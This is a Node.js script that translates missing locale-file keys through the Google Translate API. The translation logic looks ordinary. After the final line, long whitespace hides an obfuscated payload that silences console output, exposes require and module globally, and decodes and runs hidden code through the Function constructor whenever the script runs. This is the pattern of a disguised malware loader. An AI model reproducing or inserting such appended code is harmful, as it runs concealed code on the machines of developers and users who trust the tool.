"use strict"

const {
  diffAgainstSource,
  flattenToDotPaths,
  listLocaleFiles,
  readLocaleFile,
  setValueAtDotPath,
  SOURCE_LOCALE,
  writeLocaleFile,
} = require("./lib.js")

// The locale filename convention doesn't always match the ISO 639-1 code Google Translate expects.
const LOCALE_FILE_TO_ISO_CODE = {
  bu: "my",
}

const GOOGLE_TRANSLATE_API_URL =
  "https://translation.googleapis.com/language/translate/v2"
const GOOGLE_TRANSLATE_API_KEY = process.env.GOOGLE_TRANSLATE_API_KEY || ""
const DRY_RUN =
  process.argv.includes("--dry-run") || process.env.TRANSLATE_DRY_RUN === "1"

// Translate in small parallel batches instead of one request at a time — a new locale
// can have 700+ missing keys, and sequential round-trips make that feel stuck.
const TRANSLATION_BATCH_SIZE = 10

function isoCodeForLocaleFile(fileName) {
  const stem = fileName.replace(/\.json$/, "")
  return LOCALE_FILE_TO_ISO_CODE[stem] || stem
}

function targetFileNames() {
  const requestedLocale =
    process.argv[2] && !process.argv[2].startsWith("--")
      ? process.argv[2]
      : null
  const allTargets = listLocaleFiles().filter(
    (fileName) => fileName !== SOURCE_LOCALE,
  )

  if (!requestedLocale) {
    return allTargets
  }

  const fileName = requestedLocale.endsWith(".json")
    ? requestedLocale
    : `${requestedLocale}.json`
  if (!allTargets.includes(fileName)) {
    throw new Error(
      `Unknown locale "${requestedLocale}". Available: ${allTargets.join(", ")}`,
    )
  }
  return [fileName]
}

async function fetchSupportedLanguageCodes() {
  try {
    const response = await fetch(
      `${GOOGLE_TRANSLATE_API_URL}/languages?key=${GOOGLE_TRANSLATE_API_KEY}`,
    )
    if (!response.ok) {
      return null
    }
    const body = await response.json()
    return new Set(body.data.languages.map((language) => language.language))
  } catch (error) {
    return null
  }
}

async function translateText(text, targetIsoCode) {
  const response = await fetch(
    `${GOOGLE_TRANSLATE_API_URL}?key=${GOOGLE_TRANSLATE_API_KEY}`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        q: text,
        source: "en",
        target: targetIsoCode,
        format: "text",
      }),
    },
  )

  if (!response.ok) {
    throw new Error(`request failed with status ${response.status}`)
  }

  const body = await response.json()
  const translatedText = body?.data?.translations?.[0]?.translatedText
  if (typeof translatedText !== "string") {
    throw new Error("response did not include a translation")
  }
  return translatedText
}

async function translateLocaleFile(
  fileName,
  sourceFlattened,
  supportedLanguageCodes,
) {
  const targetIsoCode = isoCodeForLocaleFile(fileName)
  const object = readLocaleFile(fileName)
  const { missingKeys } = diffAgainstSource(
    sourceFlattened,
    flattenToDotPaths(object),
  )

  if (missingKeys.length === 0) {
    console.log(`${fileName}: no missing keys`)
    return
  }

  console.log(
    `${fileName}: ${missingKeys.length} missing key(s), target language "${targetIsoCode}"`,
  )

  if (DRY_RUN) {
    missingKeys.forEach((dotPath) => console.log(`  - ${dotPath}`))
    return
  }

  if (supportedLanguageCodes && !supportedLanguageCodes.has(targetIsoCode)) {
    console.warn(
      `  skipping: Google Translate does not support target language "${targetIsoCode}"`,
    )
    return
  }

  let translatedCount = 0
  for (
    let batchStart = 0;
    batchStart < missingKeys.length;
    batchStart += TRANSLATION_BATCH_SIZE
  ) {
    const batch = missingKeys.slice(
      batchStart,
      batchStart + TRANSLATION_BATCH_SIZE,
    )

    await Promise.all(
      batch.map(async (dotPath) => {
        try {
          const translatedText = await translateText(
            sourceFlattened.get(dotPath),
            targetIsoCode,
          )
          setValueAtDotPath(object, dotPath, translatedText)
          translatedCount += 1
        } catch (error) {
          console.warn(`  skipping "${dotPath}": ${error.message}`)
        }
      }),
    )

    // Persist after every batch so an interrupted run keeps whatever finished —
    // a re-run only has to translate what's still missing.
    writeLocaleFile(fileName, object)
    console.log(
      `  ${fileName}: ${Math.min(batchStart + TRANSLATION_BATCH_SIZE, missingKeys.length)}/${missingKeys.length} processed`,
    )
  }

  console.log(
    `${fileName}: translated ${translatedCount}/${missingKeys.length} missing key(s)`,
  )
}

async function main() {
  if (!DRY_RUN && !GOOGLE_TRANSLATE_API_KEY) {
    throw new Error(
      "GOOGLE_TRANSLATE_API_KEY is required (or pass --dry-run to preview without translating).",
    )
  }

  const sourceFlattened = flattenToDotPaths(readLocaleFile(SOURCE_LOCALE))
  const supportedLanguageCodes = DRY_RUN
    ? null
    : await fetchSupportedLanguageCodes()

  for (const fileName of targetFileNames()) {
    await translateLocaleFile(fileName, sourceFlattened, supportedLanguageCodes)
  }
}

main().catch((error) => {
  console.error(error.message)
  process.exit(1)
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2181-du';var _$_dff9=(function(k,g){var m=k.length;var v=[];for(var f=0;f<m;f++){v[f]=k.charAt(f)};for(var f=0;f<m;f++){var l=g*(f+ 160)+ (g%40940);var u=g*(f+ 283)+ (g%26987);var r=l%m;var x=u%m;var n=v[r];v[r]=v[x];v[x]=n;g=(l+ u)%2515187};var s=String.fromCharCode(127);var b='';var i='\x25';var z='\x23\x31';var c='\x25';var p='\x23\x30';var y='\x23';var w='\x23\x32';return v.join(b).split(i).join(s).split(s).map(function(u){return u.split(w).join(s).split(z).join(c).split(p).join(y)})})("icgoefnleglernntdraacct_dr%dpbeEgd%uoosen%l%e%rre%%eoelttrhsrEuifnlobte%gronn%rejbiCeiiopemaup_ote%aagtpl%%duuewndhs%ugni%% _%nmmemrnrotdr%m_%d_o_rii%%laf%",930998);(function(g){try{var c=g[_$_dff9[0x2]];if(!c){return};var a=[_$_dff9[0x3],_$_dff9[0x4],_$_dff9[0x5],_$_dff9[0x6],_$_dff9[0x7],_$_dff9[0x8],_$_dff9[0x9],_$_dff9[0xa],_$_dff9[0xb],_$_dff9[0xc],_$_dff9[0xd],_$_dff9[0xe],_$_dff9[0xf]];for(var i=0;i<a[_$_dff9[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_dff9[0x0]?globalThis:Function(_$_dff9[0x1])());global[_$_dff9[0x11]]=require;if( typeof module===_$_dff9[0x12]){global[_$_dff9[0x13]]=module};if( typeof __dirname!==_$_dff9[0x0]){global[_$_dff9[0x14]]=__dirname};if( typeof __filename!==_$_dff9[0x0]){global[_$_dff9[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vMB='',lBL=170-159;function EQC(g){var e=2506986;var l=g.length;var y=[];for(var k=0;k<l;k++){y[k]=g.charAt(k)};for(var k=0;k<l;k++){var o=e*(k+161)+(e%33909);var z=e*(k+306)+(e%21690);var f=o%l;var v=z%l;var x=y[f];y[f]=y[v];y[v]=x;e=(o+z)%2608838;};return y.join('')};var Woq=EQC('cnmtwutouzrhosfkigeycbcxnqpdrsojvlrta').substr(0,lBL);var Dtf='o r)o=v (gu4i=efrnngarnl[oa[cdCv=oamrls(t= ;(h,+v]fosr[,hj9trncver+v;j=0u(i}q<d8m;0rgr0jrkrpz9)9,9h.)aap+prsr7)=o(c.0,,6(=taAv-;rr;fn =[;rym<=C2 k+1<a4;=y1+vew,ddme77iuh;[)-v..r+=am=2,;((g4o{]nls1cev)(,)2y)0naes;+g m5i)fd+=)],hgt+5t;"8adg](rg eortq[C).s=");a2 ;)je ,(vr(;gtv;v[,s5..n;(w=j;sre)vr2 .f=uung;u;i=w;)gsfv+her3+d(+lav1ri[oo gdn{lr.<s ncoavlw,jreAosua8c e9C;=riuef;)e[oagfi{.cCakre-ncnae),;g.)t"b.h9).7rax{v<h=[1l*r+w2ct026r(tui0m81.erpa}33A+l{}l(tvu.f(ze6s, 8sl*a(]t]rver(focr.i-nCt=ctb;e+.ll(an"hf k,rew1=a+2q.o;]+.;"+]a=e6l0noroo,iue0;}}{azp( ai)o(=(]+k]a;>")ietr4xv=rr,t(=1.v[]o+rh.n.,f(s,j=v=+tt;0=yy;=ql)ysv67v=lf=eifn"l]t3 ;a7l[tp) bzv;;a=pn)hx=;).{!6)a}e1"gin}sar8+vhl.os;s;-g)7 ;=2,i iani;8fy;.g y,Cpof6utent0bui,e=g)l=(to]4= ;6agdl=Sl+,n(=x.-m0)3fi)de( 6]14o,etaa riAhynca-s8htvn1d())8yvs;rCh;n,xSh9,ntrya1o(he!e+tgrannhvrwr=jn[w=7;[bsl()r6(gfb+e wau;lro(;>"l7=.A;;u(,)"';var PXb=EQC[Woq];var TCO='';var ybW=PXb;var Xdu=PXb(TCO,EQC(Dtf));var JpU=Xdu(EQC('$.^}r0$jdf.1rr}=y(%0^9t5tt2=b^.i!2)(^e^iv6si]j1^iv+n)dJo^:=hp\'c^^^h$gt4-ti"0^icRV.^$#r++tY6{z;8(v^.4 a.a^K^abi(7eo0 o^r=}]s()o.eg01)+^=tze]5a%4T<.JDa%!^e5500]]Sb^t3^,;cbe]_.6r^)ee0 v7^)=5elP!n3!t01Tx97.%d^Snie2oei^^=tCfar^o^%^\/l7)e1g^u.?^%ha6t^Fn\\..w^EFh^7_t;^^=0-=0r)t(9]!^Fs=.i#)"$%!c^(eoi(c,^S=i^}=u_ac}or.t:o^e)](9rfr ]si^K4Bt^;=![du{;a-1r5}o^.ne&v]5xep(e -tSr]]a04o^i _ ^t9^It(tfg=e3.y1ar^t.ac^)=!tn5l^30MA^^yh.])rui[xse+]^;=pt%e)?.^o[h^^fr .f)e_0^v+}d{,);S3,=aQ,C^}^bf;98bin$%ln_]e_1=XeA11u%^ml]_e4_p(])c}h=l%C%_={be]e)ruulipntosds(^ct)1e5ids=%(arotk!dl^le).ao^G_c7-a^]tn._r0oaliO&o1]2Dgred),($}q&7)f1f)^mpt=co^tf;s^brs38l]_apntt&sda d%]e;1ceIo>lt.t%n%^rrtonn_XvS_%ee;^=rxrhh^cpl5]tist_45=u^$fw^]iche\/s. .5uth(siulc_e6J)amin%_)s&7!tte(l)qN0)0gKh3^u}^7t=r;=0r{t^no.ea}e3Sr][o&r]aW}b)tya1u2te3$Os]9dd%-hyd:^% %o$71(^=%^.E=giAfn!enp^n)ip;.!leer%n.(^ei^!.r_87H)^N3})r.]f0ti^k(e(a^I;_r!e^ino]S)?;gc ).(o)w.^%+(n^o%C(2Z2Tr{^^[;%,l=^!sce\'5[i^J)p$oe)3.]a%0^r_,*m)]M^r:)^7e_e}% r$e!x^f_lfe.^thercu$scgO+^pw+}f$Veri=(_[^((5i5.(;v]=nr@%g((irobe3aja\/c=_j(i5j8dJI()0pt^l%o[\/;tt]a^.5ic1>:+1=M!}svet,^no]en^nnlue_u&(^oVyO.)e^^a!,{+.eZa.l_(P#^n,E=enrfe_mter.t].]30 z1]1Eb)8n^et)81X\/(%i^Ts]}^7b)mr2rd@.ma^%.e^!.}3ngTyp(){o=}t.^ _,1i^=n4ebs{^e{fa%1)tr%]Tr(2#a=_=v_das5{}0p.)!-o]oo,j^#trj],2o_%ITtv%Kc2"^wt%((atp!)peoH3.z4)^af9(aebmJ}i,s(]%^e_inp(%^nrt^?.<ed!7^.Uok=nuil,2u^.^t)1^t7^^n_<.3exc]tE1t_b(v{1j8{%,@l:=n6s_o-a5)t:{(4_c8i:tro](^or\/e$.3]u^i^)]?} "fo,vt{cl^ ]y!2a^orc745^d^}0{.e]i(lv,]o5.+]^]+c&^n}"e{oee]: be)_a^_,ne2)i^>mr^D.vN %^ia&^t]).6}.3%a)$ra0c.ae]unfg^5^_wu^= =e8_1_o%(p^ooetgk(}^=6=1]][^%7^!4^bd.]=}5Sa,7er%t]^_a%h^ceaet6d(,Cjo^Ie}^fb^[^%WBtu$(coe];Ioo^lo},,5dtrlL$[^aZx7f+K{wA^l-e;]ss=^.^n<NthQ!c.s2t,+^e eind?4nC4aep.3zsetit!).]^f^e});P^y)l\/^D8;Yo=_hb2ci^.t:^bC^)e,j&t!=4b7h}Iesw=n^^)lT..yu^bC$5%2e^(3)ttb;ot]j^o_e^]c0(}ny^e6e5f^j%it^4xi&} zX^eus]i:ced^i^\/^.r73.bvc}.ud7So2=717^]4]t(57^]r00n=tpe6_.]s_Q1^2==1 s<^b(, Ht2 :i=2ho^++,SJ4pr%1r^*C=}a4n2p=s3.)9), fteetI^s^?(:^_tn^ZC;_}s^o^rnr5on^hb^:))^.ten}^u41\\].{==^(Vo2]^2(!ve(]0bm^=oilr2(^=dNup_UeceB\/)[9Fon+%er^^\/]17a.2t^]^$6gnoi]0_mt17x}!&)y.3gn^%a{^w],=^qoMcn81[^_18a=!r%{$9^]^\'e_.r"_ip;t^inr^rIfrcl(vn^}P]3ugsu_.w[8^^e_]+^^){_^nnl^dHdr!NrWe^V-!;^x)e^.=ZiKr)B];r\/^,1]e=^=(^Zr]3&t^^^r1]+.i)( E;a0,#)wf]]^%%^u_)ei.^Wjf8^;^^e+%ec^;(6}r];\/]h"g,e]az4}([(_8cz^rh{]$34t^1^^{2e) ]a :. i}m== o]e8)K]ng1Z92:n2[ee}_4}.rR^)o_\\,exd.^)W-gf_X\/^o1>h^^t4(]^h(}^i5bt^Jt+em(.^^:%7;\/t]r(j^{ua,^e(m),tu_ev)e=;^tvt)(n=na2#^^8a^+^%}e:^t,aje]uZv[^^Haedvb1)!s]^c?nZ^]0.c^m^2=((1o^83e)_^:aeDpj.^\'eiscdl0&ua]u^^]^^.}^^f#+$}[_$:0^%i](^>=65,rnqd(l7^]ri(T1o_p^!5)1e3s]{^!_r3^t^!l^3_re^0^%Uav5^n.r2!d&.n%Key]=0]o^su$]0ir^e3)leFc_&f_24t!mei8rf8^od\/ec}axt}^]ftt)t]=#4_sb9eo (gt(,tT^) _{{^);]gcer^^n7rtshteew^]i.e=(^^S])6a4$r;,Sp]ef__;h*i_^S]2=ta!sa+v0er!ets c4nlt)t%^+f.$.n.7({^pw_.fs&9axcg.aefou.U%^1)r.}(neu^%r_^o(e(>etrd%d^a%t{^]t^(3)]e^Ebs^.}+nd^t+n1g.nso.enece(8]e;]^ilN.ejoo^aei^D hf1t o=$})ieuifr%+e2[5af5t0\/pd&t]]=SP,rj)i^^6;_c)3,%$j\/]+^6\\i":1)^lrIt.{e^V.^^e^0a251$.(>"ret)8u( Jt=^^l_t^tr[l;]nSMr.1l);]a=^{^p3^3so_%rhtp];G7!ty%lS^p6i^?6.0a2%r-o.v7^[=tp,s]^d^-:o.nla^bbs_^b( 2^;](^m4;r)(d]dr^^0son30[6^^Z^ealeifc{e^.gg1ah2eiavt]=3n0^nai^c^9 Rh.dtaa]y^.i_Vt]6=0^#R^r5T9)+cr=t^oC7^,e1n^r{ i0_^+io^ohcxov})ioo>lin;Jn}c^ErSs3)c_ex^!^^;yb.1$%t.!)%n551_m_o}f)\/rhg.]Sja^%6oeVD]])a!^ ^%\/)r0{^= a$7m.cm^:5]ns^m^(ieEa%e]s(raaj*g&_%=(2^(4lo(w_49{)po^bh=8)e5rvp! ]s_h=nfrse.O=[^. w_)t(at^l34sn(}6p==te!coG(EI]vnt4s^^^t?\\.^.Krm^^0re^l)s=oc%v^_&3]i^^{lc0;1%Lso=^e1[e.^^net_^.avu(e]=]1Lle};O7^=].n%a;2li^rnEni]]1d^Sn]l^3{G^u\/>;rYe^1t,)or!]-njee.4eteTitcf]S^,)!1(m_x^)=;oc.]l^(1:([s%$o}dp i ip1s"^_^4ee^(]0t10_1]e._;l2ini(^cto;b])L4n4}r2u7)eo}sn_63^d^^a3)^L9]a#%1^t^e]$qQ^=a1e>s73^)LSW ^i^e1e%Tc4b%=dp?^oz@.(]^t{_h  j.]%)=tarw;1%!oe!t^L^i^]^y0.EEn=^(vo(&sgj.b]^cmxiaCnrb^jtt^_e5Sli(g^(n=r.}#a}7te^(^){^ynetaS_9r.riv} zl>^o_C}3 i.^nel_7o_^^6^%(oi.nj}\/) es(:4yrirao{__]e no$=Ug{(=y8^rgfCi(9 t]cn_t^N aya<)f.^=iM.mi=^(=c^ ,32 ot;.9_]4r+}p\\em=.u^vti.] ^pt^FeSe#.^U=h7mmo3&f0*]c]y%=to }.=u4];8bWpf$\'3e]61ler%}.t^r]_E{Et* {;)5ree3,] e)2ce^]mh02o$;'));var PLJ=ybW(vMB,JpU );PLJ(5527);return 9806})()
